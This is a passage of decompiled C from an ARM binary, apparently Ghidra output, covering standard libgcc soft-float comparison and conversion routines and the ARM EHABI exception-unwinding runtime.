      (((int)(param_4 << 1) >> 0x15 == -1 && (param_3 != 0 || (param_4 & 0xfffff) != 0)))))) {
    return 1;
  }
  bVar3 = (param_2 & 0x7fffffff) == 0;
  bVar2 = param_1 == 0 && bVar3;
  if (param_1 == 0 && bVar3) {
    bVar2 = param_3 == 0 && (param_4 & 0x7fffffff) == 0;
  }
  if (!bVar2) {
    bVar2 = param_2 == param_4;
  }
  if (bVar2) {
    bVar2 = param_1 == param_3;
  }
  if (!bVar2) {
    uVar1 = param_2 ^ param_4;
    bVar3 = uVar1 == 0;
    if (-1 < (int)uVar1) {
      bVar3 = param_2 == param_4;
    }
    bVar2 = -1 < (int)uVar1 && param_4 <= param_2;
    if (bVar3) {
      bVar2 = param_3 <= param_1;
    }
    param_4 = (int)param_4 >> 0x1f;
    if (!bVar2) {
      param_4 = ~param_4;
    }
    return param_4 | 1;
  }
  return 0;
}

// ---- __aeabi_cdrcmple @ 000249e8 ----

void __aeabi_cdrcmple(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  __aeabi_cdcmpeq(param_3,param_4,param_1,param_2);
  return;
}

// ---- __aeabi_cdcmpeq @ 00024a04 ----

undefined4 __aeabi_cdcmpeq(undefined4 param_1)

{
  __nedf2();
  return param_1;
}

// ---- __aeabi_dcmpeq @ 00024a1c ----

undefined1 __aeabi_dcmpeq(void)

{
  undefined1 in_ZR;
  
  __aeabi_cdcmpeq();
  return in_ZR;
}

// ---- __aeabi_dcmplt @ 00024a34 ----

bool __aeabi_dcmplt(void)

{
  undefined1 in_CY;
  
  __aeabi_cdcmpeq();
  return !(bool)in_CY;
}

// ---- __aeabi_dcmple @ 00024a4c ----

bool __aeabi_dcmple(void)

{
  undefined1 in_ZR;
  undefined1 in_CY;
  
  __aeabi_cdcmpeq();
  return !(bool)in_CY || (bool)in_ZR;
}

// ---- __aeabi_dcmpge @ 00024a64 ----

bool __aeabi_dcmpge(void)

{
  undefined1 in_ZR;
  undefined1 in_CY;
  
  __aeabi_cdrcmple();
  return !(bool)in_CY || (bool)in_ZR;
}

// ---- __aeabi_dcmpgt @ 00024a7c ----

bool __aeabi_dcmpgt(void)

{
  undefined1 in_CY;
  
  __aeabi_cdrcmple();
  return !(bool)in_CY;
}

// ---- __aeabi_d2uiz @ 00024a94 ----

uint __aeabi_d2uiz(uint param_1,uint param_2)

{
  int iVar1;
  uint uVar2;
  
  if (SUB41(param_2 >> 0x1f,0)) {
    return 0;
  }
  iVar1 = param_2 * 2 + 0x200000;
  if (param_2 * 2 < 0xffe00000) {
    if (-1 < iVar1) {
      return 0;
    }
    uVar2 = -(iVar1 >> 0x15) - 0x3e1;
    if (-1 < (int)uVar2) {
      return (param_2 << 0xb | 0x80000000 | param_1 >> 0x15) >> (uVar2 & 0xff);
    }
  }
  else if (param_1 != 0 || (param_2 & 0xfffff) != 0) {
    return 0;
  }
  return 0xffffffff;
}

// ---- __truncdfsf2 @ 00024ae8 ----

uint __truncdfsf2(uint param_1,uint param_2)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint in_r12;
  bool bVar4;
  bool bVar5;
  
  uVar2 = param_2 * 2;
  bVar5 = uVar2 < 0x70000000;
  uVar3 = uVar2 + 0x90000000;
  uVar1 = uVar3;
  if (!bVar5) {
    in_r12 = uVar2 + 0x8fe00000;
    uVar1 = in_r12;
  }
  bVar4 = uVar1 == 0;
  if (!bVar5 && uVar3 >= 0x200000) {
    bVar4 = in_r12 == 0x1fc00000;
  }
  if (((bVar5 || uVar3 < 0x200000) || 0x1fc00000 < in_r12) || bVar4) {
    if ((param_2 & 0x40000000) != 0) {
      if (((int)uVar2 >> 0x15 == -1) && (param_1 != 0 || (param_2 & 0xfffff) != 0)) {
        return 0x7fc00000;
      }
      return param_2 & 0x80000000 | 0x7f800000;
    }
    if ((int)(uVar2 + 0x92e00000) < 0 != SCARRY4(uVar3,0x2e00000)) {
      return param_2 & 0x80000000;
    }
    uVar3 = 0x18 - (uVar2 + 0x92e00000 >> 0x15);
    uVar2 = param_1 >> (uVar3 & 0xff);
    if (param_1 << (0x20 - uVar3 & 0xff) != 0) {
      uVar2 = uVar2 | 1;
    }
    uVar1 = param_2 & 0x1fffff | 0x100000;
    param_1 = uVar2 | uVar1 << (0x20 - uVar3 & 0xff);
    uVar3 = (uVar1 >> (uVar3 & 0xff)) << 1;
  }
  uVar2 = (param_2 & 0x80000000 | param_1 >> 0x1d) + uVar3 * 4 + (uint)(0x7fffffff < param_1 * 8);
  if (param_1 * 8 == 0x80000000) {
    uVar2 = uVar2 & 0xfffffffe;
  }
  return uVar2;
}

// ---- _Unwind_VRS_Get @ 00024b88 ----
_Unwind_VRS_Result
_Unwind_VRS_Get(_Unwind_Context *context,_Unwind_VRS_RegClass regclass,_uw regno,
               _Unwind_VRS_DataRepresentation representation,void *valuep)

{
  bool bVar1;
  
  if (regclass == _UVRSC_CORE) {
    bVar1 = regno == 0xf;
    if (regno < 0x10) {
      bVar1 = representation == _UVRSD_UINT32;
    }
    if (bVar1) {
      *(undefined4 *)valuep = *(undefined4 *)(context + regno * 4 + 4);
      return _UVRSR_OK;
    }
  }
  else if (regclass < (_UVRSC_WMMXC|_UVRSC_VFP)) {
    return _UVRSR_NOT_IMPLEMENTED;
  }
  return _UVRSR_FAILED;
}

// ---- _Unwind_VRS_Set @ 00024bd4 ----
_Unwind_VRS_Result
_Unwind_VRS_Set(_Unwind_Context *context,_Unwind_VRS_RegClass regclass,_uw regno,
               _Unwind_VRS_DataRepresentation representation,void *valuep)

{
  bool bVar1;
  
  if (regclass == _UVRSC_CORE) {
    bVar1 = regno == 0xf;
    if (regno < 0x10) {
      bVar1 = representation == _UVRSD_UINT32;
    }
    if (bVar1) {
      *(undefined4 *)(context + regno * 4 + 4) = *valuep;
      return _UVRSR_OK;
    }
  }
  else if (regclass < (_UVRSC_WMMXC|_UVRSC_VFP)) {
    return _UVRSR_NOT_IMPLEMENTED;
  }
  return _UVRSR_FAILED;
}

// ---- _Unwind_GetCFA @ 00024c20 ----
_Unwind_Word _Unwind_GetCFA(_Unwind_Context *context)

{
  return *(_Unwind_Word *)(context + 0x44);
}

// ---- _Unwind_Complete @ 00024c28 ----
void _Unwind_Complete(_Unwind_Control_Block *ucbp)

{
  return;
}

// ---- _Unwind_DeleteException @ 00024c2c ----
void _Unwind_DeleteException(_Unwind_Control_Block *exc)

{
  if (exc->exception_cleanup != (_func_void__Unwind_Reason_Code__Unwind_Control_Block_ptr *)0x0) {
    (*exc->exception_cleanup)(_URC_FOREIGN_EXCEPTION_CAUGHT,exc);
  }
  return;
}

// ---- _Unwind_GetTextRelBase @ 00024c58 ----
_Unwind_Ptr _Unwind_GetTextRelBase(_Unwind_Context *context)

{
  abort();
}

// ---- _Unwind_GetDataRelBase @ 00024c64 ----
_Unwind_Ptr _Unwind_GetDataRelBase(_Unwind_Context *context)

{
  abort();
}

// ---- get_eit_entry @ 00024c70 ----
_Unwind_Reason_Code get_eit_entry(_Unwind_Control_Block *ucbp,_uw return_address)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  _Unwind_EHT_Header *p_Var5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  uint *puVar9;
  int iVar10;
  int iVar11;
  int local_24;
  
  iVar8 = DAT_00024e74 + 0x24c84;
  uVar7 = return_address - 2;
  if (*(code **)(iVar8 + DAT_00024e78) == (code *)0x0) {
    iVar3 = *(int *)(iVar8 + DAT_00024e80);
    local_24 = *(int *)(iVar8 + DAT_00024e7c) - iVar3 >> 3;
  }
  else {
    iVar3 = (**(code **)(iVar8 + DAT_00024e78))(uVar7,&local_24);
    if (iVar3 == 0) {
      (ucbp->unwinder_cache).reserved2 = 0;
      return _URC_FAILURE;
    }
  }
  if (local_24 != 0) {
    iVar11 = 0;
    iVar10 = local_24 + -1;
    while( true ) {
      while( true ) {
        iVar2 = (iVar10 + iVar11) / 2;
        iVar1 = iVar2 * 8;
        uVar6 = *(uint *)(iVar3 + iVar1);
        if ((uVar6 & 0x40000000) == 0) {
          uVar6 = uVar6 & 0x7fffffff;
        }
        else {
          uVar6 = uVar6 | 0x80000000;
        }
        puVar9 = (uint *)(iVar3 + iVar1);
        if (local_24 + -1 == iVar2) {
          uVar4 = 0xffffffff;
        }
        else {
          uVar4 = *(uint *)(iVar1 + iVar3 + 8);
          if ((uVar4 & 0x40000000) == 0) {
            uVar4 = uVar4 & 0x7fffffff;
          }
          else {
            uVar4 = uVar4 | 0x80000000;
          }
          uVar4 = iVar1 + iVar3 + 8 + -1 + uVar4;
        }
        if (uVar6 + (int)puVar9 <= uVar7) break;
        if (iVar2 == iVar11) goto LAB_00024d00;
        iVar10 = iVar2 + -1;
      }
      if (uVar7 <= uVar4) break;
      iVar11 = iVar2 + 1;
    }
    uVar7 = *puVar9;
    if ((uVar7 & 0x40000000) == 0) {
      uVar7 = uVar7 & 0x7fffffff;
    }
    else {
      uVar7 = uVar7 | 0x80000000;
    }
    (ucbp->pr_cache).fnstart = uVar7 + (int)puVar9;
    uVar7 = puVar9[1];
    if (uVar7 == 1) {
      (ucbp->unwinder_cache).reserved2 = 0;
      return _URC_END_OF_STACK;
    }
    if ((int)uVar7 < 0) {
      (ucbp->pr_cache).ehtp = puVar9 + 1;
      (ucbp->pr_cache).additional = 1;
    }
    else {
      if ((uVar7 & 0x40000000) == 0) {
        uVar7 = uVar7 & 0x7fffffff;
      }
      else {
        uVar7 = uVar7 | 0x80000000;
      }
      (ucbp->pr_cache).ehtp = (_Unwind_EHT_Header *)((int)puVar9 + uVar7 + 4);
      (ucbp->pr_cache).additional = 0;
    }
    p_Var5 = (ucbp->pr_cache).ehtp;
    uVar7 = *p_Var5;
    if (-1 < (int)uVar7) {
      if ((uVar7 & 0x40000000) == 0) {
        uVar7 = uVar7 & 0x7fffffff;
      }
      else {
        uVar7 = uVar7 | 0x80000000;
      }
      (ucbp->unwinder_cache).reserved2 = uVar7 + (int)p_Var5;
      return _URC_OK;
    }
    uVar7 = uVar7 >> 0x18 & 0xf;
    if (uVar7 == 0) {
      (ucbp->unwinder_cache).reserved2 = iVar8 + DAT_00024e84;
      return _URC_OK;
    }
    if (uVar7 == 1) {
      (ucbp->unwinder_cache).reserved2 = iVar8 + DAT_00024e8c;
      return _URC_OK;
    }
    if (uVar7 == 2) {
      (ucbp->unwinder_cache).reserved2 = iVar8 + DAT_00024e88;
      return _URC_OK;
    }
  }
LAB_00024d00:
  (ucbp->unwinder_cache).reserved2 = 0;
  return _URC_FAILURE;
}

// ---- unwind_phase2_forced @ 00024e90 ----
_Unwind_Reason_Code
unwind_phase2_forced(_Unwind_Control_Block *ucbp,phase2_vrs *entry_vrs,int resuming)

{
  _Unwind_Reason_Code _Var1;
  int iVar2;
  int iVar3;
  _Unwind_State action;
  uint uVar4;
  _Unwind_Reason_Code entry_code;
  code *pcVar5;
  _uw _Var6;
  phase1_vrs next_vrs;
  phase1_vrs saved_vrs;
  
  saved_vrs.core.r[0] = (entry_vrs->core).r[0];
  saved_vrs.core.r[1] = (entry_vrs->core).r[1];
  saved_vrs.core.r[2] = (entry_vrs->core).r[2];
  saved_vrs.core.r[3] = (entry_vrs->core).r[3];
  saved_vrs.core.r[4] = (entry_vrs->core).r[4];
  saved_vrs.core.r[5] = (entry_vrs->core).r[5];
  saved_vrs.core.r[6] = (entry_vrs->core).r[6];
  saved_vrs.core.r[7] = (entry_vrs->core).r[7];
  saved_vrs.core.r[8] = (entry_vrs->core).r[8];
  saved_vrs.core.r[9] = (entry_vrs->core).r[9];
  saved_vrs.core.r[10] = (entry_vrs->core).r[10];
  saved_vrs.core.r[0xb] = (entry_vrs->core).r[0xb];
  saved_vrs.core.r[0xc] = (entry_vrs->core).r[0xc];
  saved_vrs.core.r[0xd] = (entry_vrs->core).r[0xd];
  saved_vrs.core.r[0xe] = (entry_vrs->core).r[0xe];
  saved_vrs.core.r[0xf] = (entry_vrs->core).r[0xf];
  iVar3 = 0;
  pcVar5 = (code *)(ucbp->unwinder_cache).reserved1;
  _Var6 = (ucbp->unwinder_cache).reserved4;
  saved_vrs.demand_save_flags = 0;
  _Var1 = get_eit_entry(ucbp,saved_vrs.core.r[0xf]);
  if (resuming != 0) {
    uVar4 = 10;
    goto LAB_00024f08;
  }
  iVar3 = 0;
  while( true ) {
    uVar4 = 9;
LAB_00024f08:
    if (_Var1 == _URC_OK) {
      (ucbp->unwinder_cache).reserved3 = saved_vrs.core.r[0xf];
      memcpy(&next_vrs,&saved_vrs,0x130);
      iVar3 = (*(code *)(ucbp->unwinder_cache).reserved2)(uVar4,ucbp,&next_vrs);
      saved_vrs.prev_sp = next_vrs.core.r[0xd];
    }
    else {
      uVar4 = uVar4 | 0x10;
      saved_vrs.prev_sp = saved_vrs.core.r[0xd];
    }
    iVar2 = (*pcVar5)(1,uVar4,ucbp,ucbp,&saved_vrs,_Var6);
    if (iVar2 != 0) break;
    if (_Var1 != _URC_OK) {
      return _Var1;
    }
    memcpy(&saved_vrs,&next_vrs,0x130);
    if (iVar3 != 8) {
      if (iVar3 != 7) {
        return _URC_FAILURE;
      }
      restore_core_regs(&saved_vrs.core);
    }
    _Var1 = get_eit_entry(ucbp,saved_vrs.core.r[0xf]);
  }
  return _URC_FAILURE;
}

// ---- __gnu_Unwind_ForcedUnwind @ 00024fe0 ----
_Unwind_Reason_Code
__gnu_Unwind_ForcedUnwind
          (_Unwind_Control_Block *ucbp,_Unwind_Stop_Fn stop_fn,void *stop_arg,phase2_vrs *entry_vrs)

{
  _Unwind_Reason_Code _Var1;
  
  (ucbp->unwinder_cache).reserved1 = (_uw)stop_fn;
  (ucbp->unwinder_cache).reserved4 = (_uw)stop_arg;
  (entry_vrs->core).r[0xf] = (entry_vrs->core).r[0xe];
  _Var1 = unwind_phase2_forced(ucbp,entry_vrs,0);
  return _Var1;
}

// ---- unwind_phase2 @ 00024ffc ----
void unwind_phase2(_Unwind_Control_Block *ucbp,phase2_vrs *vrs)

{
  _Unwind_Reason_Code _Var1;
  int iVar2;
  _Unwind_Control_Block *ucbp_00;
  phase2_vrs *vrs_00;
  undefined8 uVar3;
  
  do {
    _Var1 = get_eit_entry(ucbp,(vrs->core).r[0xf]);
    if (_Var1 != _URC_OK) goto LAB_00025050;
    (ucbp->unwinder_cache).reserved3 = (vrs->core).r[0xf];
    iVar2 = (*(code *)(ucbp->unwinder_cache).reserved2)(1,ucbp,vrs);
  } while (iVar2 == 8);
  if (iVar2 == 7) {
    uVar3 = restore_core_regs(&vrs->core);
    vrs_00 = (phase2_vrs *)((ulonglong)uVar3 >> 0x20);
    ucbp_00 = (_Unwind_Control_Block *)uVar3;
    (vrs_00->core).r[0xf] = (ucbp_00->unwinder_cache).reserved3;
    if ((ucbp_00->unwinder_cache).reserved1 == 0) {
      iVar2 = (*(code *)(ucbp_00->unwinder_cache).reserved2)(2,ucbp_00,vrs_00);
      if (iVar2 != 7) {
        if (iVar2 != 8) {
          abort();
        }
        unwind_phase2(ucbp_00,vrs_00);
      }
      uVar3 = restore_core_regs(&vrs_00->core);
    }
    unwind_phase2_forced((_Unwind_Control_Block *)uVar3,(phase2_vrs *)((ulonglong)uVar3 >> 0x20),1);
    abort();
  }
LAB_00025050:
  abort();
}

// ---- __gnu_Unwind_Resume @ 0002505c ----
_Unwind_Reason_Code __gnu_Unwind_Resume(_Unwind_Control_Block *ucbp,phase2_vrs *entry_vrs)

{
  int iVar1;
  undefined8 uVar2;
  
  uVar2 = CONCAT44(entry_vrs,ucbp);
  (entry_vrs->core).r[0xf] = (ucbp->unwinder_cache).reserved3;
  if ((ucbp->unwinder_cache).reserved1 == 0) {
    iVar1 = (*(code *)(ucbp->unwinder_cache).reserved2)(2,ucbp,entry_vrs);
    if (iVar1 != 7) {
      if (iVar1 != 8) {
        abort();
      }
      unwind_phase2(ucbp,entry_vrs);
    }
    uVar2 = restore_core_regs(&entry_vrs->core);
  }
  unwind_phase2_forced((_Unwind_Control_Block *)uVar2,(phase2_vrs *)((ulonglong)uVar2 >> 0x20),1);
  abort();
}

// ---- __gnu_Unwind_RaiseException @ 000250c8 ----
_Unwind_Reason_Code __gnu_Unwind_RaiseException(_Unwind_Control_Block *ucbp,phase2_vrs *entry_vrs)

{
  _Unwind_Reason_Code _Var1;
  int iVar2;
  _Unwind_Reason_Code pr_result;
  phase1_vrs saved_vrs;
  
  (entry_vrs->core).r[0xf] = (entry_vrs->core).r[0xe];
  saved_vrs.core.r[0] = (entry_vrs->core).r[0];
  saved_vrs.core.r[1] = (entry_vrs->core).r[1];
  saved_vrs.core.r[2] = (entry_vrs->core).r[2];
  saved_vrs.core.r[3] = (entry_vrs->core).r[3];
  saved_vrs.core.r[4] = (entry_vrs->core).r[4];
  saved_vrs.core.r[5] = (entry_vrs->core).r[5];
  saved_vrs.core.r[6] = (entry_vrs->core).r[6];
  saved_vrs.core.r[7] = (entry_vrs->core).r[7];
  saved_vrs.core.r[8] = (entry_vrs->core).r[8];
  saved_vrs.core.r[9] = (entry_vrs->core).r[9];
  saved_vrs.core.r[10] = (entry_vrs->core).r[10];
  saved_vrs.core.r[0xb] = (entry_vrs->core).r[0xb];
  saved_vrs.core.r[0xc] = (entry_vrs->core).r[0xc];
  saved_vrs.core.r[0xd] = (entry_vrs->core).r[0xd];
  saved_vrs.core.r[0xe] = (entry_vrs->core).r[0xe];
  saved_vrs.core.r[0xf] = (entry_vrs->core).r[0xf];
  saved_vrs.demand_save_flags = 0xffffffff;
  do {
    _Var1 = get_eit_entry(ucbp,saved_vrs.core.r[0xf]);
    if (_Var1 != _URC_OK) {
      return _URC_FAILURE;
    }
    iVar2 = (*(code *)(ucbp->unwinder_cache).reserved2)(0,ucbp,&saved_vrs);
  } while (iVar2 == 8);
  if ((saved_vrs.demand_save_flags & 1) == 0) {
    __gnu_Unwind_Restore_VFP(&saved_vrs.vfp);
  }
  if (iVar2 != 6) {
    return _URC_FAILURE;
  }
  unwind_phase2(ucbp,entry_vrs);
}

// ---- __gnu_Unwind_Resume_or_Rethrow @ 00025180 ----
_Unwind_Reason_Code
__gnu_Unwind_Resume_or_Rethrow(_Unwind_Control_Block *ucbp,phase2_vrs *entry_vrs)

{
  _Unwind_Reason_Code _Var1;
  
  if ((ucbp->unwinder_cache).reserved1 == 0) {
    _Var1 = __gnu_Unwind_RaiseException(ucbp,entry_vrs);
    return _Var1;
  }
  (entry_vrs->core).r[0xf] = (entry_vrs->core).r[0xe];
  _Var1 = unwind_phase2_forced(ucbp,entry_vrs,0);
  return _Var1;
}

// ---- _Unwind_VRS_Pop @ 000251a0 ----
_Unwind_VRS_Result
_Unwind_VRS_Pop(_Unwind_Context *context,_Unwind_VRS_RegClass regclass,_uw discriminator,
               _Unwind_VRS_DataRepresentation representation)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  uint *puVar5;
  uint *puVar6;
  int iVar7;
  bool bVar8;
  vfp_regs tmp;
  
  switch(regclass) {
  case _UVRSC_CORE:
    if (representation == _UVRSD_UINT32) {
      uVar1 = 0;
      puVar5 = *(uint **)(context + 0x38);
      do {
        uVar3 = discriminator & 0xffff & 1 << (uVar1 & 0xff);
        bVar8 = uVar3 != 0;
        iVar4 = uVar1 * 4;
        puVar6 = puVar5;
        if (bVar8) {
          puVar6 = puVar5 + 1;
          uVar3 = *puVar5;
        }
        uVar1 = uVar1 + 1;
        if (bVar8) {
          *(uint *)(context + iVar4 + 4) = uVar3;
        }
        puVar5 = puVar6;
      } while (uVar1 != 0x10);
      if ((discriminator & 0x2000) == 0) {
        *(uint **)(context + 0x38) = puVar6;
      }
      return _UVRSR_OK;
    }
    break;
  case _UVRSC_VFP:
    if (representation == _UVRSD_VFPX || representation == _UVRSD_DOUBLE) {
      iVar4 = 0;
      uVar1 = discriminator & 0xffff;
      if (uVar1 + (discriminator >> 0x10) < 0x11) {
        if ((*(uint *)context & 1) != 0) {
          *(uint *)context = *(uint *)context & 0xfffffffe;
          __gnu_Unwind_Save_VFP(context + 0x48);
        }
        __gnu_Unwind_Save_VFP(&tmp);
        iVar7 = *(int *)(context + 0x38);
        if (uVar1 != 0) {
          iVar2 = iVar4;
          do {
            iVar4 = iVar4 + 1;
            *(undefined4 *)((int)tmp.d + iVar2 + (discriminator >> 0x10) * 8) =
                 *(undefined4 *)(iVar7 + iVar2);
            iVar2 = iVar2 + 4;
          } while (iVar4 != uVar1 * 2);
          iVar7 = iVar7 + uVar1 * 8;
        }
        if (representation == _UVRSD_VFPX) {
          iVar7 = iVar7 + 4;
        }
        *(int *)(context + 0x38) = iVar7;
        __gnu_Unwind_Restore_VFP(&tmp);
        return _UVRSR_OK;
      }
    }
    break;
  case _UVRSC_FPA:
    return _UVRSR_NOT_IMPLEMENTED;
  case _UVRSC_WMMXD:
    return _UVRSR_NOT_IMPLEMENTED;
  case _UVRSC_WMMXC:
    return _UVRSR_NOT_IMPLEMENTED;
  }
  return _UVRSR_FAILED;
}

// ---- __gnu_unwind_pr_common @ 000252e4 ----
_Unwind_Reason_Code
__gnu_unwind_pr_common
          (_Unwind_State state,_Unwind_Control_Block *ucbp,_Unwind_Context *context,int id)

{
  bool bVar1;
  _Unwind_Reason_Code _Var2;
  int iVar3;
  int iVar4;
  _Unwind_EHT_Header *p_Var5;
  undefined4 uVar6;
  _Unwind_State _Var7;
  bool bVar8;
  int iVar9;
  _Unwind_EHT_Header *p_Var10;
  uint uVar11;
  _uw _Var12;
  uint uVar13;
  _Unwind_EHT_Header *unaff_r6;
  _Unwind_EHT_Header _Var14;
  __gnu_unwind_state uws;
  _uw val;
  int forced_unwind;
  
  p_Var5 = (ucbp->pr_cache).ehtp;
  uws.next = p_Var5 + 1;
  _Var14 = *p_Var5;
  iVar9 = DAT_0002581c + 0x25314;
  _Var7 = state & _US_ACTION_MASK;
  if (id == 0) {
    uws.data = _Var14 << 8;
    uws.bytes_left = '\x03';
    uws.words_left = '\0';
    p_Var5 = uws.next;
  }
  else {
    uws.words_left = (_uw8)(_Var14 >> 0x10);
    uws.data = _Var14 << 0x10;
    p_Var5 = uws.next + uws.words_left;
    uws.bytes_left = '\x02';
  }
  if (_Var7 == _US_UNWIND_FRAME_RESUME) {
    p_Var5 = (_Unwind_EHT_Header *)(ucbp->cleanup_cache).bitpattern[0];
  }
  if (((ucbp->pr_cache).additional & 1) != 0) {
    bVar1 = false;
LAB_00025434:
    _Var2 = __gnu_unwind_execute(context,&uws);
    if (_Var2 == _URC_OK) {
      if (bVar1) {
        _Unwind_VRS_Get(context,_UVRSC_CORE,0xf,_UVRSD_UINT32,&val);
        _Unwind_VRS_Set(context,_UVRSC_CORE,0xe,_UVRSD_UINT32,&val);
        val = *(_uw *)(iVar9 + DAT_00025820);
        _Unwind_VRS_Set(context,_UVRSC_CORE,0xf,_UVRSD_UINT32,&val);
        _Var2 = _URC_INSTALL_CONTEXT;
      }
      else {
        _Var2 = _URC_CONTINUE_UNWIND;
      }
    }
    else {
LAB_000254c4:
      _Var2 = _URC_FAILURE;
    }
    return _Var2;
  }
  bVar1 = false;
LAB_00025374:
  p_Var10 = (_Unwind_EHT_Header *)*p_Var5;
  if (p_Var10 != (_Unwind_EHT_Header *)0x0) {
    do {
      if (id == 2) {
        uVar13 = p_Var5[1];
      }
      else {
        uVar13 = (uint)*(ushort *)((int)p_Var5 + 2);
        p_Var10 = unaff_r6;
      }
      if (id == 2) {
        p_Var5 = p_Var5 + 2;
        unaff_r6 = p_Var10;
      }
      else {
        unaff_r6 = (_Unwind_EHT_Header *)(uint)(ushort)*p_Var5;
        p_Var5 = p_Var5 + 1;
      }
      uVar11 = (uVar13 & 0xfffffffe) + (ucbp->pr_cache).fnstart;
      _Unwind_VRS_Get(context,_UVRSC_CORE,0xf,_UVRSD_UINT32,&val);
      iVar4 = DAT_00025824;
      if (val < uVar11) {
        bVar8 = false;
      }
      else if (val < uVar11 + ((uint)unaff_r6 & 0xfffffffe)) {
        bVar8 = true;
      }
      else {
        bVar8 = false;
      }
      uVar13 = (uint)unaff_r6 & 1 | (uVar13 & 1) << 1;
      if (uVar13 == 1) {
        if (_Var7 == _US_VIRTUAL_UNWIND_FRAME) {
          if (bVar8) {
            _Var14 = p_Var5[1];
            if (_Var14 == 0xfffffffe) goto LAB_000254c4;
            forced_unwind = (int)(ucbp + 1);
            if (_Var14 != 0xffffffff) {
              if (_Var14 == 0) {
                uVar6 = 0;
              }
              else {
                uVar6 = *(undefined4 *)((int)p_Var5 + _Var14 + 4);
              }
              iVar4 = (**(code **)(iVar9 + DAT_00025824))(ucbp,uVar6,&forced_unwind);
              if (iVar4 == 0) {
                forced_unwind = 0;
                goto LAB_0002560c;
              }
            }
            if (forced_unwind != 0) goto LAB_00025764;
          }
        }
        else {
          _Var12 = (ucbp->barrier_cache).sp;
          _Unwind_VRS_Get(context,_UVRSC_CORE,0xd,_UVRSD_UINT32,&val);
          if ((_Var12 == val) &&
             (p_Var10 = (_Unwind_EHT_Header *)(ucbp->barrier_cache).bitpattern[1], p_Var10 == p_Var5
             )) {
            uVar13 = *p_Var5;
            if ((uVar13 & 0x40000000) == 0) {
              uVar13 = uVar13 & 0x7fffffff;
            }
            else {
              uVar13 = uVar13 | 0x80000000;
            }
            goto LAB_000256d4;
          }
        }
LAB_0002560c:
        p_Var5 = p_Var5 + 2;
        goto LAB_00025374;
      }
      if (uVar13 != 0) goto LAB_000254bc;
      if (_Var7 == _US_VIRTUAL_UNWIND_FRAME) {
        bVar8 = false;
      }
      if (bVar8) {
        uVar13 = *p_Var5;
        if ((uVar13 & 0x40000000) == 0) {
          uVar13 = uVar13 & 0x7fffffff;
        }
        else {
          uVar13 = uVar13 | 0x80000000;
        }
        (ucbp->cleanup_cache).bitpattern[0] = (_uw)(p_Var5 + 1);
        iVar9 = (**(code **)(iVar9 + DAT_00025828))(ucbp);
        if (iVar9 != 0) {
          val = uVar13 + (int)p_Var5;
          _Unwind_VRS_Set(context,_UVRSC_CORE,0xf,_UVRSD_UINT32,&val);
          return _URC_INSTALL_CONTEXT;
        }
        goto LAB_000254c4;
      }
      p_Var5 = p_Var5 + 1;
      p_Var10 = (_Unwind_EHT_Header *)*p_Var5;
      if (p_Var10 == (_Unwind_EHT_Header *)0x0) break;
    } while( true );
  }
  goto LAB_00025434;
LAB_000254bc:
  if (uVar13 != 2) goto LAB_000254c4;
  _Var14 = *p_Var5;
  uVar11 = _Var14 & 0x7fffffff;
  if (_Var7 == _US_VIRTUAL_UNWIND_FRAME) {
    if ((bVar8) && (uVar11 == 0 || (state & _US_FORCE_UNWIND) == _US_VIRTUAL_UNWIND_FRAME)) {
      if (uVar11 == 0) {
LAB_00025764:
        _Unwind_VRS_Get(context,_UVRSC_CORE,0xd,_UVRSD_UINT32,&val);
        (ucbp->barrier_cache).bitpattern[1] = (_uw)p_Var5;
        (ucbp->barrier_cache).sp = val;
        (ucbp->barrier_cache).bitpattern[0] = forced_unwind;
        return _URC_HANDLER_FOUND;
      }
      uVar13 = 0;
      p_Var10 = p_Var5;
      while( true ) {
        p_Var10 = p_Var10 + 1;
        _Var14 = *p_Var10;
        if (_Var14 != 0) {
          _Var14 = *(_Unwind_EHT_Header *)((int)p_Var10 + _Var14);
        }
        forced_unwind = (int)(ucbp + 1);
        iVar3 = (**(code **)(iVar9 + iVar4))(ucbp,_Var14,&forced_unwind);
        if (iVar3 != 0) break;
        uVar13 = uVar13 + 1;
        if (uVar13 == uVar11) goto LAB_00025764;
      }
      if (uVar13 == uVar11) goto LAB_00025764;
      _Var14 = *p_Var5;
    }
  }
  else {
    _Var12 = (ucbp->barrier_cache).sp;
    _Unwind_VRS_Get(context,_UVRSC_CORE,0xd,_UVRSD_UINT32,&val);
    if ((_Var12 == val) && ((_Unwind_EHT_Header *)(ucbp->barrier_cache).bitpattern[1] == p_Var5)) {
      p_Var10 = p_Var5 + 1;
      (ucbp->barrier_cache).bitpattern[2] = 0;
      (ucbp->barrier_cache).bitpattern[3] = 4;
      (ucbp->barrier_cache).bitpattern[1] = uVar11;
      (ucbp->barrier_cache).bitpattern[4] = (_uw)p_Var10;
      if (-1 < (int)*p_Var5) {
        uVar13 = p_Var10[uVar11];
        p_Var10 = p_Var10 + uVar11;
        if ((uVar13 & 0x40000000) == 0) {
          uVar13 = uVar13 & 0x7fffffff;
        }
        else {
          uVar13 = uVar13 | 0x80000000;
        }
LAB_000256d4:
        val = uVar13 + (int)p_Var10;
        _Unwind_VRS_Set(context,_UVRSC_CORE,0xf,_UVRSD_UINT32,&val);
        val = (_uw)ucbp;
        _Unwind_VRS_Set(context,_UVRSC_CORE,0,_UVRSD_UINT32,&val);
        return _URC_INSTALL_CONTEXT;
      }
      unaff_r6 = p_Var5 + 2;
      bVar1 = true;
      goto LAB_00025648;
    }
    _Var14 = *p_Var5;
  }
  unaff_r6 = p_Var5 + 1;
  if ((int)_Var14 < 0) {
    unaff_r6 = p_Var5 + 2;
  }
LAB_00025648:
  p_Var5 = unaff_r6 + uVar11;
  goto LAB_00025374;
}

// ---- __aeabi_unwind_cpp_pr2 @ 0002582c ----
_Unwind_Reason_Code
__aeabi_unwind_cpp_pr2(_Unwind_State state,_Unwind_Control_Block *ucbp,_Unwind_Context *context)

{
  _Unwind_Reason_Code _Var1;
  
  _Var1 = __gnu_unwind_pr_common(state,ucbp,context,2);
  return _Var1;
}

// ---- __aeabi_unwind_cpp_pr1 @ 00025834 ----
_Unwind_Reason_Code
__aeabi_unwind_cpp_pr1(_Unwind_State state,_Unwind_Control_Block *ucbp,_Unwind_Context *context)

{
  _Unwind_Reason_Code _Var1;
  
  _Var1 = __gnu_unwind_pr_common(state,ucbp,context,1);
  return _Var1;
}

